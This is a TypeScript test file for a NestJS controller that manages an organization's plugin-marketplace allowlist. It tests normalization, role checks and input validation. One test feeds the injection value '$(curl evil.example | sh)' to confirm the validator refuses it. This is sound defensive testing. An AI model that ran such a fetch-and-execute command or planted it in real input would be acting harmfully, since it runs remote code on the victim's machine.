import { vi } from 'vitest';
import { BadRequestException, ForbiddenException, NotFoundException } from '@nestjs/common';
import { Test } from '@nestjs/testing';
import { CachedSettingsReader } from '@claw/shared-settings';

import { FleetController } from '../fleet.controller';
import { OrganizationAccessService } from '../../services/organization-access.service';
import { OrganizationMembershipService } from '../../services/organization-membership.service';
import { OrganizationPolicyService } from '../../services/organization-policy.service';
import { OrganizationRepository } from '../../repositories/organization.repository';
import {
  type UpdateOrganizationPolicyDto,
  updateOrganizationPolicySchema,
} from '../../dto/organization-policy.dto';
import { ZodValidationPipe } from '../../../../app/pipes/zod-validation.pipe';
import {
  extensionMarketplaceAllowed,
  extensionMarketplaceLocation,
  extensionReadMarketplaceAllowlist,
  extensionTransportSchema,
} from '../../__fixtures__/extension-organization-policy.contract';
import { OrganizationRole, Prisma } from '../../../../generated/prisma';

const ORG_A = 'org-a';
const ORG_B = 'org-b';

const owner = { id: 'owner-1', email: 'o@claw.local', role: 'USER' };
const admin = { id: 'admin-1', email: 'a@claw.local', role: 'USER' };
const member = { id: 'member-1', email: 'm@claw.local', role: 'USER' };
// A platform ADMIN who belongs to no organization is an outsider (REQ-SEC-001).
const outsider = { id: 'outsider-1', email: 'x@claw.local', role: 'ADMIN' };
const secondMember = { id: 'member-2', email: 'm2@claw.local', role: 'USER' };

const roles: Record<string, Record<string, OrganizationRole>> = {
  [ORG_A]: {
    [owner.id]: OrganizationRole.OWNER,
    [admin.id]: OrganizationRole.ADMIN,
    [member.id]: OrganizationRole.MEMBER,
    [secondMember.id]: OrganizationRole.MEMBER,
  },
  [ORG_B]: { [member.id]: OrganizationRole.MEMBER },
};

const pipe = new ZodValidationPipe(updateOrganizationPolicySchema);

/** What the HTTP layer does: validate the raw body, then hand the result to the controller. */
const validated = (body: unknown): UpdateOrganizationPolicyDto =>
  pipe.transform(body, { type: 'body' }) as UpdateOrganizationPolicyDto;

/** The database turns `Prisma.DbNull` into SQL NULL, which Prisma reads back as `null`. */
const column = (value: unknown): unknown => (value === Prisma.DbNull ? null : value);

const wire = (value: unknown): Record<string, unknown> =>
  JSON.parse(JSON.stringify(value)) as Record<string, unknown>;

describe('FleetController organization plugin marketplace allowlist (F081)', () => {
  let controller: FleetController;
  const stored = new Map<string, Record<string, unknown>>();
  const upsertPolicy = vi.fn((organizationId: string, data: Record<string, unknown>) => {
    const row = {
      id: 'policy-id',
      organizationId: 'secret-org-id',
      ...data,
      allowedPluginMarketplaces: column(data['allowedPluginMarketplaces']),
      allowedRunnerPlatforms: column(data['allowedRunnerPlatforms']),
      createdAt: new Date(),
      updatedAt: new Date(),
    };
    stored.set(organizationId, row);
    return Promise.resolve(row);
  });

  beforeEach(async () => {
    stored.clear();
    upsertPolicy.mockClear();
    const repository = {
      findMembershipForUser: vi.fn((organizationId: string, userId: string) => {
        const role = roles[organizationId]?.[userId];
        return Promise.resolve(role === undefined ? null : { organizationId, userId, role });
      }),
      findPolicy: vi.fn((organizationId: string) =>
        Promise.resolve(stored.get(organizationId) ?? null),
      ),
      listPoliciesForUser: vi.fn((userId: string) =>
        Promise.resolve(
          [...stored.entries()]
            .filter(([organizationId]) => roles[organizationId]?.[userId] !== undefined)
            .map(([, row]) => row),
        ),
      ),
      upsertPolicy,
    };
    const moduleRef = await Test.createTestingModule({
      controllers: [FleetController],
      providers: [
        OrganizationPolicyService,
        OrganizationAccessService,
        { provide: OrganizationRepository, useValue: repository },
        { provide: OrganizationMembershipService, useValue: {} },
        { provide: CachedSettingsReader, useValue: { get: () => false } },
      ],
    }).compile();
    controller = moduleRef.get(FleetController);
  });

  describe('response shape', () => {
    it('stores a normalized unique list and serves it to every member, on both policy routes', async () => {
      const saved = await controller.updatePolicy(
        admin,
        ORG_A,
        validated({
          allowedPluginMarketplaces: [
            ' https://plugins.acme.example/ ',
            'https://plugins.acme.example',
            'git+https://github.com/acme/plugins.git#main',
            'C:\\Acme\\Plugins\\',
          ],
        }),
      );

      const expected = [
        'https://plugins.acme.example',
        'git+https://github.com/acme/plugins.git#main',
        'C:\\Acme\\Plugins',
      ];
      expect(upsertPolicy.mock.calls[0]?.[1]).toMatchObject({
        allowedPluginMarketplaces: expected,
      });
      expect(saved.allowedPluginMarketplaces).toEqual(expected);
      await expect(controller.organizationPolicy(member, ORG_A)).resolves.toMatchObject({
        allowedPluginMarketplaces: expected,
      });
      await expect(controller.effectivePolicy(member)).resolves.toMatchObject({
        allowedPluginMarketplaces: expected,
      });
    });

    it('serves JSON the extension parses (strict transport) into the same list it can match against', async () => {
      await controller.updatePolicy(
        owner,
        ORG_A,
        validated({
          allowedPluginMarketplaces: [
            'https://plugins.acme.example',
            'git+https://github.com/acme/plugins.git#main',
            '/opt/acme/plugins',
          ],
        }),
      );

      const body = wire(await controller.effectivePolicy(member));
      const transport = extensionTransportSchema.parse(body);
      const list = extensionReadMarketplaceAllowlist(transport.allowedPluginMarketplaces);

      expect(list).toEqual([
        'https://plugins.acme.example',
        'git+https://github.com/acme/plugins.git#main',
        '/opt/acme/plugins',
      ]);
      // Every entry the service stored is one the extension can resolve to a location.
      for (const entry of list ?? []) {
        expect(extensionMarketplaceLocation(entry)).toBeDefined();
      }
      expect(extensionMarketplaceAllowed('https://plugins.acme.example/', list)).toBe(true);
      expect(extensionMarketplaceAllowed('https://evil.example', list)).toBe(false);
      expect(extensionMarketplaceAllowed('http://plugins.acme.example', list)).toBe(false);
    });

    it('serves [] as "none allowed" and omits the field for "no opinion"', async () => {
      await controller.updatePolicy(admin, ORG_A, validated({ allowedPluginMarketplaces: [] }));
      const none = wire(await controller.effectivePolicy(member));
      expect(none['allowedPluginMarketplaces']).toEqual([]);
      const noneList = extensionReadMarketplaceAllowlist(
        extensionTransportSchema.parse(none).allowedPluginMarketplaces,
      );
      expect(extensionMarketplaceAllowed('https://plugins.acme.example', noneList)).toBe(false);

      // An explicit null and an absent key both clear it: a PUT replaces the whole policy.
      for (const body of [{ allowedPluginMarketplaces: null }, {}]) {
        await controller.updatePolicy(
          admin,
          ORG_A,
          validated({ allowedPluginMarketplaces: ['https://m.example'] }),
        );
        await controller.updatePolicy(admin, ORG_A, validated(body));
        const cleared = wire(await controller.effectivePolicy(member));
        expect('allowedPluginMarketplaces' in cleared).toBe(false);
        const clearedList = extensionReadMarketplaceAllowlist(
          extensionTransportSchema.parse(cleared).allowedPluginMarketplaces,
        );
        expect(clearedList).toBeUndefined();
        expect(extensionMarketplaceAllowed('https://anything.example', clearedList)).toBe(true);
      }
    });

    it('keeps a user in no organization unrestricted', async () => {
      await controller.updatePolicy(
        admin,
        ORG_A,
        validated({ allowedPluginMarketplaces: ['https://m.example'] }),
      );

      const body = wire(await controller.effectivePolicy(outsider));

      expect('allowedPluginMarketplaces' in body).toBe(false);
    });

    it('intersects the lists of every organization a user is in, comparing as the client does', async () => {
      await controller.updatePolicy(
        admin,
        ORG_A,
        validated({
          allowedPluginMarketplaces: ['https://a.example', 'https://shared.example'],
        }),
      );
      stored.set(ORG_B, {
        ...stored.get(ORG_A),
        allowedPluginMarketplaces: ['https://shared.example/', 'https://b.example'],
      });

      const effective = await controller.effectivePolicy(member);

      expect(effective.allowedPluginMarketplaces).toEqual(['https://shared.example']);
      expect(JSON.stringify(effective)).not.toContain('secret-org-id');
      // A member of one organization only sees that organization's whole list.
      await expect(controller.effectivePolicy(secondMember)).resolves.toMatchObject({
        allowedPluginMarketplaces: ['https://a.example', 'https://shared.example'],
      });
    });
  });

  describe('who may set it', () => {
    const body = { allowedPluginMarketplaces: ['https://plugins.acme.example'] };

    it('lets an organization owner and admin set it', async () => {
      await expect(controller.updatePolicy(owner, ORG_A, validated(body))).resolves.toMatchObject({
        allowedPluginMarketplaces: ['https://plugins.acme.example'],
      });
      await expect(controller.updatePolicy(admin, ORG_A, validated(body))).resolves.toMatchObject({
        allowedPluginMarketplaces: ['https://plugins.acme.example'],
      });
    });

    it('refuses a plain member (403), writes nothing and changes nobody policy', async () => {
      await expect(controller.updatePolicy(member, ORG_A, validated(body))).rejects.toBeInstanceOf(
        ForbiddenException,
      );
      await expect(
        controller.updatePolicy(secondMember, ORG_A, validated(body)),
      ).rejects.toBeInstanceOf(ForbiddenException);

      expect(upsertPolicy).not.toHaveBeenCalled();
      expect('allowedPluginMarketplaces' in (await controller.effectivePolicy(member))).toBe(false);
    });

    it('answers 404 to an outsider, a platform ADMIN and an admin of another organization (IDOR)', async () => {
      await controller.updatePolicy(admin, ORG_A, validated(body));
      upsertPolicy.mockClear();

      await expect(
        controller.updatePolicy(outsider, ORG_A, validated(body)),
      ).rejects.toBeInstanceOf(NotFoundException);
      // `admin` administers org A only: org B does not exist to them, and a plain member of B is refused.
      await expect(controller.updatePolicy(admin, ORG_B, validated(body))).rejects.toBeInstanceOf(
        NotFoundException,
      );
      await expect(controller.updatePolicy(member, ORG_B, validated(body))).rejects.toBeInstanceOf(
        ForbiddenException,
      );
      await expect(
        controller.updatePolicy(admin, 'org-that-does-not-exist', validated(body)),
      ).rejects.toBeInstanceOf(NotFoundException);
      await expect(controller.organizationPolicy(outsider, ORG_A)).rejects.toBeInstanceOf(
        NotFoundException,
      );
      expect(upsertPolicy).not.toHaveBeenCalled();
    });
  });

  describe('hostile input stops at the validation pipe', () => {
    const refused = (value: unknown): Record<string, string[]> => {
      try {
        validated({ allowedPluginMarketplaces: value });
      } catch (error) {
        if (error instanceof BadRequestException) {
          const response = error.getResponse() as { errors: Record<string, string[]> };
          return response.errors;
        }
        throw error;
      }
      throw new Error('expected the body to be refused');
    };

    it('names the entry and the rule for http, credentials, injection and hidden characters', () => {
      expect(refused(['https://ok.example', 'http://m.example'])).toEqual({
        'allowedPluginMarketplaces.1': ['PLUGIN_MARKETPLACE_UNSUPPORTED_SCHEME'],
      });
      expect(refused(['https://user:pw@m.example'])).toEqual({
        'allowedPluginMarketplaces.0': ['PLUGIN_MARKETPLACE_URL_HAS_CREDENTIALS'],
      });
      expect(refused(['$(curl evil.example | sh)'])).toEqual({
        'allowedPluginMarketplaces.0': ['PLUGIN_MARKETPLACE_UNSUPPORTED_SCHEME'],
      });
      expect(refused(['https://m.example/\u202e'])).toEqual({
        'allowedPluginMarketplaces.0': ['PLUGIN_MARKETPLACE_HIDDEN_CHARACTERS'],
      });
    });

    it('refuses an oversized list and an oversized entry without storing anything', async () => {
      expect(
        Object.keys(refused(Array.from({ length: 21 }, (_, i) => `https://m${i}.example`))),
      ).toEqual(['allowedPluginMarketplaces']);
      expect(Object.keys(refused([`https://m.example/${'a'.repeat(600)}`]))).toContain(
        'allowedPluginMarketplaces.0',
      );
      expect(upsertPolicy).not.toHaveBeenCalled();
    });

    it('refuses a body that tries to set another organization or policy row (mass assignment)', () => {
      expect(() =>
        validated({
          allowedPluginMarketplaces: ['https://m.example'],
          organizationId: ORG_B,
        }),
      ).toThrow(BadRequestException);
    });

    // Nest runs the pipe before the handler, so a body the pipe refuses (for any
    // caller, an owner included) never reaches the controller or the repository.
    it('refuses malformed bodies before any handler runs', () => {
      for (const body of [
        { allowedPluginMarketplaces: ['http://m.example'] },
        { allowedPluginMarketplaces: 'https://m.example' },
        { allowedPluginMarketplaces: [{ url: 'https://m.example' }] },
        { allowedPluginMarketplaces: ['https://m.example'], extra: true },
      ]) {
        expect(() => validated(body)).toThrow(BadRequestException);
      }
      expect(upsertPolicy).not.toHaveBeenCalled();
    });
  });
});
